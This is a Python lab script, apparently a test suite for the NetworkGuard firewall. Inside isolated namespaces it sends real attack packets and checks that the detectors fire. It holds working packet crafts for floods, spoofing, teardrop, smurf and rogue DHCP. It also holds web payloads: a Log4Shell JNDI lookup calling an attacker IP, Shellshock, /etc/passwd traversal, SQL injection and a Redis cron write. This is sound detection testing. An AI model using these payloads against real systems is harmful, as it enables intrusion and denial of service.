#!/usr/bin/env python3
"""Real packets against the real service, in an isolated network.

    lab.py BUILD_DIRECTORY [ENGINE]

Two network namespaces are connected by a virtual cable. The service runs in the first
one ("target") and Scapy sends from the second one ("attacker"). Nothing leaves these
namespaces: there is no route to another network, and the program refuses to start when
it finds one. Run it as root in a container, see tests/network/run.sh.

Without an engine, every detector of the catalog that can be triggered from the network
is verified with a real attack. With an engine, its rules are verified with connections
of several protocols and layers.
"""

import contextlib
import json
import os
import pathlib
import socket
import subprocess
import sys
import tempfile
import threading
import time

os.environ["PYTHONWARNINGS"] = "ignore"
from scapy.all import *  # noqa: E402,F401,F403  (the names of the protocols)

conf.verb = 0
ROOT = pathlib.Path(__file__).resolve().parents[2]
TARGET, ATTACKER, FORGED = "10.99.0.1", "10.99.0.2", "10.99.0.66"
TARGET6, ATTACKER6 = "fd99::1", "fd99::2"
RESULTS = []


def check(name, condition, details=""):
    RESULTS.append(bool(condition))
    print(f"  {'ok  ' if condition else 'FAIL'} {name}" + (f"  [{details}]" if details and not condition else ""), flush=True)


def run(*command, ok=True):
    result = subprocess.run(command, capture_output=True, text=True)
    if ok and result.returncode:
        sys.exit(f"{' '.join(command)}: {result.stderr or result.stdout}")
    return result


def wait(condition, seconds=8):
    limit = time.monotonic() + seconds
    while time.monotonic() < limit:
        if value := condition():
            return value
        time.sleep(0.15)
    return condition()


# ------------------------------------------------------------------ Surroundings


def build_network():
    if any(line.split()[1] == "00000000" for line in open("/proc/net/route").readlines()[1:]):
        sys.exit("This computer has a route to other networks. Use tests/network/run.sh.")
    run("ip", "link", "set", "lo", "up")
    run("ip", "netns", "add", "attacker")
    run("ip", "link", "add", "ng0", "type", "veth", "peer", "name", "ng1", "netns", "attacker")
    for prefix, device, v4, v6 in (((), "ng0", TARGET, TARGET6), (("ip", "netns", "exec", "attacker"), "ng1", ATTACKER, ATTACKER6)):
        run(*prefix, "ip", "address", "add", f"{v4}/24", "dev", device)
        run(*prefix, "ip", "address", "add", f"{v6}/64", "dev", device, "nodad")
        run(*prefix, "ip", "link", "set", device, "up")
        run(*prefix, "ip", "link", "set", "lo", "up")
    time.sleep(0.5)


@contextlib.contextmanager
def attacker():
    """The sockets created here belong to the namespace of the attacker."""
    with open("/proc/self/ns/net") as home, open("/run/netns/attacker") as other:
        libc = __import__("ctypes").CDLL(None, use_errno=True)
        if libc.setns(other.fileno(), 0x40000000):
            raise OSError("setns")
        try:
            yield
        finally:
            libc.setns(home.fileno(), 0x40000000)


class Service:
    def __init__(self, build):
        self.build = pathlib.Path(build)
        self.state = tempfile.mkdtemp(prefix="lab-")
        self.data = pathlib.Path(tempfile.mkdtemp(prefix="lab-data-"))
        (self.data / "attacks.json").write_bytes((ROOT / "data/catalog/attacks.json").read_bytes())
        program = self.build / "src/networkguard.bpf.o"
        if program.exists():
            (self.data / "networkguard.bpf.o").write_bytes(program.read_bytes())
        self.data.chmod(0o755)
        self.log = open("/tmp/service.log", "ab")
        self.start()

    def start(self):
        self.process = subprocess.Popen(
            [self.build / "src/networkguard-managerd", "--session-bus", "--state", self.state, "--data", self.data,
             "--sensor", self.build / "src/networkguard-sensor", "--client", self.build / "src/networkguard-manager-cli"],
            stdout=self.log, stderr=self.log)
        if not wait(lambda: self.cli("status", ok=False).returncode in (0, 3) and self.json("status")["sensorReady"], 15):
            sys.exit(open("/tmp/service.log").read()[-3000:])

    def stop(self):
        self.process.terminate()
        self.process.wait(10)

    def cli(self, *arguments, ok=True):
        result = subprocess.run([self.build / "src/networkguard-manager-cli", "--session-bus", *arguments], capture_output=True, text=True)
        if ok and result.returncode:
            print("   ", *arguments, "->", result.returncode, result.stderr.strip())
        return result

    def json(self, *arguments):
        text = self.cli(*arguments, "--json", ok=False).stdout
        return json.loads(text) if text.strip() else None

    def attacks(self):
        return {item["detector"]: item for item in self.json("attacks")}


def serve():
    """Services of the target, that answer on both families."""
    def tcp(port):
        server = socket.create_server(("::", port), family=socket.AF_INET6, dualstack_ipv6=True, backlog=64)

        def loop():
            while True:
                client, _ = server.accept()
                threading.Thread(target=answer, args=(client,), daemon=True).start()

        def answer(client):
            with client, contextlib.suppress(OSError):
                client.settimeout(3)
                client.recv(4096)
                client.sendall(b"HTTP/1.0 200 OK\r\n\r\n")
        threading.Thread(target=loop, daemon=True).start()

    def udp(port):
        server = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        server.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        server.bind(("::", port))

        def loop():
            while True:
                data, address = server.recvfrom(2048)
                server.sendto(b"answer", address)
        threading.Thread(target=loop, daemon=True).start()
    for port in (21, 22, 23, 80, 443, 445, 3389, 5900, 6379, 8080):
        tcp(port)
    for port in (443, 5000, 5001):
        udp(port)


def tcp_connect(host, port, payload=b"GET / HTTP/1.0\r\n\r\n", timeout=0.7):
    try:
        with socket.create_connection((host, port), timeout) as client:
            client.sendall(payload)
            return "open" if client.recv(64) else "closed"
    except ConnectionRefusedError:
        return "refused"
    except (TimeoutError, OSError):
        return "filtered"


def udp_exchange(host, port, timeout=0.7):
    with socket.socket(socket.AF_INET6 if ":" in host else socket.AF_INET, socket.SOCK_DGRAM) as client:
        client.settimeout(timeout)
        try:
            client.connect((host, port))
            client.send(b"hello")
            return "open" if client.recv(64) == b"answer" else "other"
        except ConnectionRefusedError:
            return "refused"
        except (TimeoutError, OSError):
            return "filtered"


# ------------------------------------------------------------------ Attacks


def attack_catalog(target_mac):
    """Detector and the packets that trigger it. Every one is a real, known attack."""
    me = get_if_hwaddr("ng1")
    link = Ether(src=me, dst=target_mac)
    everybody = Ether(src=me, dst="ff:ff:ff:ff:ff:ff")
    ip = link / IP(src=ATTACKER, dst=TARGET)
    ip6 = link / IPv6(src=ATTACKER6, dst=TARGET6)
    router = Ether(src=me, dst="33:33:00:00:00:01")
    ra = IPv6(src="fe80::bad", dst="ff02::1", hlim=255)
    big = fragment(IP(src=ATTACKER, dst=TARGET, id=77) / ICMP() / Raw(b"X" * 65000), 1480)
    last = IP(src=ATTACKER, dst=TARGET, id=77, flags=0, frag=8189, proto=1) / Raw(b"Y" * 600)
    ntp = b"\x17\x00\x03\x2a" + b"\x00" * 4
    leak = b"\x16\x03\x01\x00\x05hello"
    return {
        "packet.malformed": [link / Raw(bytes.fromhex("4f0000144242000040060000") + socket.inet_aton(ATTACKER) + socket.inet_aton(TARGET))],
        "ip.land": [link / IP(src=TARGET, dst=TARGET) / TCP(sport=80, dport=80, flags="S")],
        "ip.spoofed-source": [link / IP(src="127.0.0.1", dst=TARGET) / UDP(sport=9, dport=5000) / b"x"],
        "ip.source-routing": [link / IP(src=ATTACKER, dst=TARGET, options=[IPOption_LSRR(routers=[TARGET])]) / ICMP()],
        "ip.tiny-fragment": [link / IP(src=ATTACKER, dst=TARGET, id=5, flags="MF", proto=6) / Raw(bytes(TCP(sport=40000, dport=80, flags="S"))[:8])],
        "ip.teardrop": [link / IP(src=ATTACKER, dst=TARGET, id=6, flags="MF", proto=17) / Raw(b"A" * 40), link / IP(src=ATTACKER, dst=TARGET, id=6, frag=3, proto=17) / Raw(b"B" * 8)],
        "ipv6.routing-header": [ip6 / IPv6ExtHdrRouting(type=0, addresses=["fd99::5"]) / ICMPv6EchoRequest()],
        "icmp.ping-of-death": [link / part for part in big] + [link / last],
        "icmp.smurf": [everybody / IP(src=ATTACKER, dst="10.99.0.255") / ICMP()],
        "icmp.redirect": [ip / ICMP(type=5, code=1, gw=FORGED) / IP(src=TARGET, dst="10.99.0.9") / UDP()],
        "icmp.flood": [ip / ICMP(seq=i) for i in range(400)],
        "icmpv6.bad-neighbor": [router / ra / ICMPv6ND_RA() / ICMPv6NDOptRDNSS(len=4, dns=["fd99::a", "fd99::b"])],
        "icmpv6.rogue-router": [router / IPv6(src=f"fe80::{i}", dst="ff02::1", hlim=255) / ICMPv6ND_RA() / ICMPv6NDOptPrefixInfo(prefix="fd66::") for i in (1, 2)],
        "icmpv6.router-flood": [router / IPv6(src=f"fe80::1:{i:x}", dst="ff02::1", hlim=255) / ICMPv6ND_RA() / ICMPv6NDOptPrefixInfo(prefix=f"fd66:{i:x}::") for i in range(120)],
        "icmpv6.neighbor-spoofing": [Ether(src=mac, dst="33:33:00:00:00:01") / IPv6(src="fd99::7", dst="ff02::1", hlim=255) / ICMPv6ND_NA(tgt="fd99::7", R=0, S=0, O=1) / Raw(b"\x02\x01" + bytes.fromhex(mac.replace(":", "")))
                                     for mac in ("02:00:00:00:00:07", "02:00:00:00:00:66") * 3],
        "arp.spoofing": [Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, hwsrc=mac, psrc="10.99.0.9", pdst=TARGET) for mac in ("02:00:00:00:00:09", "02:00:00:00:00:66") * 3],
        "arp.flood": [everybody / ARP(op=1, hwsrc=me, psrc=ATTACKER, pdst=f"10.99.0.{i % 250 + 1}") for i in range(400)],
        "dhcp.rogue-server": [Ether(src=f"02:00:00:00:01:0{i}", dst="ff:ff:ff:ff:ff:ff") / IP(src=f"10.99.0.{i}", dst="255.255.255.255") / UDP(sport=67, dport=68) /
                              BOOTP(op=2, yiaddr="10.99.0.77", siaddr=f"10.99.0.{i}") / DHCP(options=[("message-type", "offer"), ("server_id", f"10.99.0.{i}"), "end"]) for i in (3, 4)],
        "tcp.syn-flood": [link / IP(src=f"10.99.{i % 200 + 1}.{i % 250 + 1}", dst=TARGET) / TCP(sport=1024 + i, dport=80, flags="S") for i in range(1200)],
        "tcp.illegal-flags": [ip / TCP(sport=40001, dport=80, flags="SF")],
        "tcp.winnuke": [ip / TCP(sport=40002, dport=139, flags="PAU", urgptr=3) / b"bye"],
        "tcp.sack-panic": [ip / TCP(sport=40003, dport=80, flags="S", options=[("MSS", 48), ("SAckOK", b"")])],
        "udp.flood": [ip / UDP(sport=1024 + i % 5000, dport=5000) / b"x" for i in range(5000)],
        "udp.fraggle": [everybody / IP(src=ATTACKER, dst="10.99.0.255") / UDP(sport=7, dport=19) / b"x"],
        "udp.reflection": [link / IP(src=f"10.99.0.{i % 40 + 10}", dst=TARGET) / UDP(sport=11211, dport=5001) / Raw(b"VALUE" * 200) for i in range(1500)],
        "scan.syn": [ip / TCP(sport=41000, dport=port, flags="S") for port in range(2000, 2040)],
        "scan.null": [ip / TCP(sport=41001, dport=port, flags=0) for port in range(2100, 2140)],
        "scan.fin": [ip / TCP(sport=41002, dport=port, flags="F") for port in range(2200, 2240)],
        "scan.xmas": [ip / TCP(sport=41003, dport=port, flags="FPU") for port in range(2300, 2340)],
        "scan.udp": [ip / UDP(sport=41004, dport=port) / b"x" for port in range(2400, 2440)],
        "ntp.monlist": [ip / UDP(sport=41005, dport=123) / Raw(ntp)],
        "memcached.amplification": [ip / UDP(sport=41006, dport=11211) / Raw(b"\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n")],
        "dns.amplification": [ip / UDP(sport=41007, dport=53) / DNS(rd=1, qd=DNSQR(qname="example.org", qtype=255)) for _ in range(30)],
        "mssql.slammer": [ip / UDP(sport=41008, dport=1434) / Raw(b"\x04" + b"\x01" * 96 + bytes.fromhex("dcc9b042eb0e0101010101010170ae420170ae42"))],
        "tls.heartbleed": leak,
    }


def verify_attacks(service):
    print("Attacks against the detection")
    with attacker():
        target_mac = srp1(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=TARGET), iface="ng1", timeout=2)[ARP].hwsrc
        catalog = attack_catalog(target_mac)
        catalog.pop("tls.heartbleed")
        for detector, packets in catalog.items():
            sendp(packets, iface="ng1")
            if detector in ("tcp.syn-flood", "udp.flood"):
                time.sleep(0.5)  # The next attacks must not be lost with those of the flood.
        # Attacks inside connections: the source is real, so it can be blocked.
        for port, service_name in ((22, "ssh"), (21, "ftp"), (23, "telnet"), (3389, "rdp"), (5900, "vnc")):
            for _ in range(16):
                tcp_connect(TARGET, port, b"login\r\n")
        contents = {
            "web.log4shell": (80, b"GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: ${jndi:ldap://10.99.0.2/a}\r\n\r\n"),
            "web.shellshock": (80, b"GET /cgi-bin/a HTTP/1.1\r\nHost: x\r\nUser-Agent: () { :;}; /bin/id\r\n\r\n"),
            "web.apache-traversal": (80, b"GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1\r\nHost: x\r\n\r\n"),
            "web.path-traversal": (8080, b"GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n"),
            "web.sql-injection": (8080, b"GET /item?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1\r\nHost: x\r\n\r\n"),
            "web.struts": (8080, b"GET / HTTP/1.1\r\nHost: x\r\nContent-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}\r\n\r\n"),
            "ftp.vsftpd": (21, b"USER anonymous:)\r\n"),
            "redis.command": (6379, b"*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$16\r\n/var/spool/cron/\r\n"),
            # A heartbeat that announces 16 KiB and contains nothing.
            "tls.heartbleed": (443, bytes.fromhex("1803020003014000")),
        }
        for port, content in contents.values():
            tcp_connect(TARGET, port, content)
    # A worm on this computer would look for other computers in the same way.
    conf.ifaces.reload()
    sendp([Ether(src=target_mac, dst="02:00:00:00:00:09") / IP(src=TARGET, dst=f"10.99.0.{i}") / TCP(sport=42000 + i, dport=445, flags="S") for i in range(10, 60)], iface="ng0")
    expected = set(catalog) | {f"login.{name}" for name in ("ssh", "ftp", "telnet", "rdp", "vnc")} | set(contents) | {"scan.outgoing"}
    wait(lambda: not expected - set(service.attacks()), 12)
    found = service.attacks()
    for detector in sorted(expected):
        check(detector, detector in found)
    untested = {item["id"] for section in ("detectors", "signatures") for item in json.loads((ROOT / "data/catalog/attacks.json").read_text())[section]} - expected
    print("  not sent here, covered by the unit tests:", ", ".join(sorted(untested)))
    check("connected attacks are marked as verified", found.get("web.log4shell", {}).get("verified"))
    check("forged packets are not marked as verified", not found.get("ip.land", {}).get("verified", True))
    check("the service survived", service.process.poll() is None and service.json("status")["sensorReady"])


def verify_quiet(service):
    """Ordinary traffic must not raise an alarm."""
    print("Ordinary traffic")
    with attacker():
        for port in (80, 443, 8080):
            for _ in range(3):
                tcp_connect(TARGET, port)
        for host in (TARGET, TARGET6):
            udp_exchange(host, 5000)
            run("ip", "netns", "exec", "attacker", "ping", "-c", "3", "-i", "0.2", host, ok=False)
    time.sleep(2)
    check("no false alarm", not service.attacks(), str(list(service.attacks())))
    log = wait(lambda: [item for item in service.json("log") or [] if item["ends"]["destinationPort"] == 8080])
    check("the accesses are recorded", log)


def verify_defense(service):
    print("Automatic defense and port knocking")
    policy = service.json("status")["policy"]
    policy["autoBlockMinutes"] = 5
    request(service, "setPolicy", {"policy": policy})
    service.cli("firewall", "on", "--keep", "tcp:80")
    service.cli("firewall", "confirm")
    request(service, "saveKnock", {"name": "ssh", "steps": ["tcp:7000", "udp:9000", "tcp:8000"], "openPort": 22, "openSeconds": 30, "enabled": True, "openProtocol": "tcp", "windowSeconds": 15})
    time.sleep(0.5)
    with attacker():
        check("ssh is closed before the sequence", tcp_connect(TARGET, 22) == "filtered")
        knock = [str(service.build / "src/networkguard-manager-cli"), "knock", TARGET]
        run("ip", "netns", "exec", "attacker", *knock, "tcp:7000,tcp:8000,udp:9000", ok=False)
        time.sleep(0.7)
        check("a wrong sequence opens nothing", tcp_connect(TARGET, 22) == "filtered")
        run("ip", "netns", "exec", "attacker", *knock, "tcp:7000,udp:9000,tcp:8000")
        check("the sequence opens the port", wait(lambda: tcp_connect(TARGET, 22) == "open", 5))
        check("another computer stays outside", tcp_connect(TARGET6, 22) == "filtered")
        tcp_connect(TARGET, 80, b"GET /?x=${jndi:ldap://10.99.0.2/a} HTTP/1.1\r\nHost: x\r\n\r\n")
        check("the attacker is blocked", wait(lambda: tcp_connect(TARGET, 80) == "filtered", 6))
    check("the block is temporary", any(rule["origin"] == "defense" and rule["expires"] for rule in service.json("rules")))


def request(service, name, arguments):
    result = run("busctl", "--user", "--json=short", "call", "io.github.thierryg.NetworkGuardManager1", "/io/github/thierryg/NetworkGuardManager1",
                 "io.github.thierryg.NetworkGuardManager1", "Execute", "ss", name, json.dumps(arguments), ok=False)
    if result.returncode:
        print("   ", name, result.stderr.strip())


# ------------------------------------------------------------------ Engines


def provide_firewalld():
    """The container has no service manager: this one only starts firewalld."""
    if not pathlib.Path("/usr/sbin/firewalld").exists():
        return
    script = pathlib.Path("/usr/local/sbin/rc-service")
    script.write_text("#!/bin/sh\n[ \"$1 $2\" = 'firewalld start' ] || exit 0\n/usr/sbin/firewalld --nofork >/tmp/firewalld.log 2>&1 &\n"
                      "for i in $(seq 40); do firewall-cmd --state >/dev/null 2>&1 && exit 0; sleep 0.25; done; exit 1\n")
    script.chmod(0o755)
    pathlib.Path("/run/dbus").mkdir(exist_ok=True)
    run("dbus-uuidgen", "--ensure")
    run("dbus-daemon", "--system", "--fork")
    os.environ["PATH"] = "/usr/local/sbin:" + os.environ["PATH"]


def rule(service, *arguments):
    before = {item["id"] for item in service.json("rules")}
    if service.cli("rule", "add", *arguments).returncode:
        return None
    return next(iter({item["id"] for item in service.json("rules")} - before))


def verify_engine(service, engine):
    print(f"Engine {engine}")
    foreign = None
    if engine in ("nftables", "ebpf"):
        run("nft", "add table inet administrator; add chain inet administrator mine; add rule inet administrator mine tcp dport 1 accept")
        foreign = lambda: run("nft", "list", "table", "inet", "administrator", ok=False).stdout  # noqa: E731
    elif engine in ("iptables", "ufw"):
        run("iptables", "-A", "OUTPUT", "-p", "tcp", "--dport", "1", "-m", "comment", "--comment", "administrator", "-j", "ACCEPT")
        foreign = lambda: [line for line in run("iptables-save").stdout.splitlines() if "administrator" in line]  # noqa: E731
    elif engine == "firewalld":
        run("rc-service", "firewalld", "start")
        run("firewall-cmd", "--permanent", "--add-port=7777/tcp")
        run("firewall-cmd", "--reload")
        foreign = lambda: run("firewall-cmd", "--permanent", "--list-all", ok=False).stdout  # noqa: E731
    before = foreign() if foreign else None
    result = service.cli("engine", engine)
    if result.returncode:
        check(f"{engine} can be chosen", False, result.stderr)
        return
    with attacker():
        check("everything is open at first", engine == "firewalld" or tcp_connect(TARGET, 8080) == "open" and udp_exchange(TARGET, 5000) == "open")
    check("activation", service.cli("firewall", "on", "--keep", "tcp:80").returncode == 0)
    service.cli("firewall", "confirm")
    with attacker():
        for host, family in ((TARGET, "IPv4"), (TARGET6, "IPv6")):
            check(f"{family}: the kept TCP port answers", tcp_connect(host, 80) == "open")
            check(f"{family}: another TCP port is blocked", tcp_connect(host, 8080) == "filtered")
            check(f"{family}: UDP is blocked", udp_exchange(host, 5000) == "filtered")
            check(f"{family}: ping is accepted", run("ip", "netns", "exec", "attacker", "ping", "-c", "1", "-W", "1", host, ok=False).returncode == 0)
    # What the computer starts itself must work, with its answers.
    with attacker():
        server = socket.create_server(("::", 9443), family=socket.AF_INET6, dualstack_ipv6=True)
        thread = threading.Thread(target=lambda: [answer_once(server) for _ in range(2)], daemon=True)
        thread.start()
    if engine == "ebpf":
        # Both ends share the control group of this container, so the engine also filters
        # what the simulated remote computer receives.
        rule(service, "allow", "in", "tcp", "--port", "9443")
    check("outgoing connections work", tcp_connect(ATTACKER, 9443) == "open" and tcp_connect(ATTACKER6, 9443) == "open")

    if engine == "ufw":
        print("  the blocked flows of UFW come from the kernel log, which a container cannot read")
    else:
        flows = wait(lambda: [item for item in service.json("blocked") or [] if item["ends"]["destinationPort"] == 8080], 6)
        check("the blocked flow is reported", flows)
        if flows:
            flow = next((item for item in flows if item["ends"]["family"] == "ipv4"), flows[0])
            check("with its source and protocol", flow["ends"]["source"] == ATTACKER and flow["ends"]["protocol"] == "tcp", str(flow["ends"]))
            check("with the system of the sender", "Linux" in flow["system"], flow["system"])
            details = service.json("inspect", str(flow["id"]))
            check("with the content of the packet", details and len(details["layers"]) >= 2)
            check("accepting it opens the port", service.cli("allow", str(flow["id"])).returncode == 0)
            with attacker():
                check("the port answers after the decision", tcp_connect(TARGET, 8080) == "open")
                check("the decision is limited to this port", tcp_connect(TARGET, 443) == "filtered")
    identifier = rule(service, "allow", "in", "udp", "--port", "5000-5001", "--from", "10.99.0.0/24")
    with attacker():
        check("range of UDP ports from a network", udp_exchange(TARGET, 5000) == "open" and udp_exchange(TARGET, 5001) == "open")
        check("the network limits the rule", udp_exchange(TARGET6, 5000) == "filtered")
    if identifier:
        service.cli("rule", "disable", str(identifier))
        with attacker():
            check("a disabled rule has no effect", udp_exchange(TARGET, 5001) == "filtered")
    quic = rule(service, "allow", "in", "quic")
    with attacker():
        check("QUIC opens UDP 443 only", udp_exchange(TARGET, 443) == "open" and tcp_connect(TARGET, 443) == "filtered")
    if quic:
        service.cli("rule", "remove", str(quic))
    rule(service, "block", "in", "tcp", "--from", ATTACKER, "--port", "80")
    with attacker():
        check("the blacklist has priority", tcp_connect(TARGET, 80) == "filtered")
        check("and concerns only this address", tcp_connect(TARGET6, 80) == "open")
    rule(service, "block" if engine == "ebpf" else "reject", "out", "tcp", "--to", ATTACKER, "--port", "9443")
    check("outgoing flow refused", tcp_connect(ATTACKER, 9443, timeout=1.5) != "open")
    for _ in range(3):
        service.cli("rule", "add", "allow", "in", "tcp", "--port", "8081")
    service.stop()
    with attacker():
        check("the firewall stays active when the service stops", tcp_connect(TARGET6, 8080) == "filtered")
    service.start()
    with attacker():
        check("and after its restart", tcp_connect(TARGET6, 8080) == "filtered" and tcp_connect(TARGET6, 80) == "open")
    probe = service.cli("ports", "--probe", "--json", ok=False)
    ports = {(item["port"], item["protocol"], item["family"]): item["external"] for item in json.loads(probe.stdout or "[]")}
    check("the external measure sees the open port", ports.get((80, "tcp", "ipv6"), "") == "open" or ports.get((80, "tcp", "ipv4"), "") == "open", str(ports)[:300])
    check("the external measure sees the filtered port", "filtered" in {ports.get((3389, "tcp", family)) for family in ("ipv4", "ipv6")})
    check("deactivation", service.cli("firewall", "off").returncode == 0)
    with attacker():
        check("everything is open again", engine == "firewalld" or tcp_connect(TARGET, 443) == "open" and udp_exchange(TARGET, 5000) == "open")
    if foreign:
        check("the rules of the administrator did not change", foreign() == before and before)
    service.stop()
    leftovers = run("nft", "list", "ruleset", ok=False).stdout + run("iptables-save", ok=False).stdout
    run(str(service.build / "src/networkguard-managerd"), "--release", "--state", service.state, "--data", str(service.data), ok=False)
    leftovers = run("nft", "list", "ruleset", ok=False).stdout + run("iptables-save", ok=False).stdout
    check("nothing remains after the release", "networkguard" not in leftovers.lower(), leftovers[-300:])


def answer_once(server):
    client, _ = server.accept()
    with client, contextlib.suppress(OSError):
        client.recv(1024)
        client.sendall(b"answer")


def main():
    build, engine = sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else ""
    build_network()
    provide_firewalld()
    serve()
    conf.ifaces.reload()
    service = Service(build)
    try:
        if engine:
            verify_engine(service, engine)
        else:
            verify_quiet(service)
            verify_attacks(service)
            verify_defense(service)
    finally:
        if service.process.poll() is None:
            service.stop()
    if not all(RESULTS):
        print("--- end of the service log")
        print(open("/tmp/service.log").read()[-2500:])
    print(f"{engine or 'attacks'}: {RESULTS.count(True)} of {len(RESULTS)} verifications succeed")
    return 0 if all(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
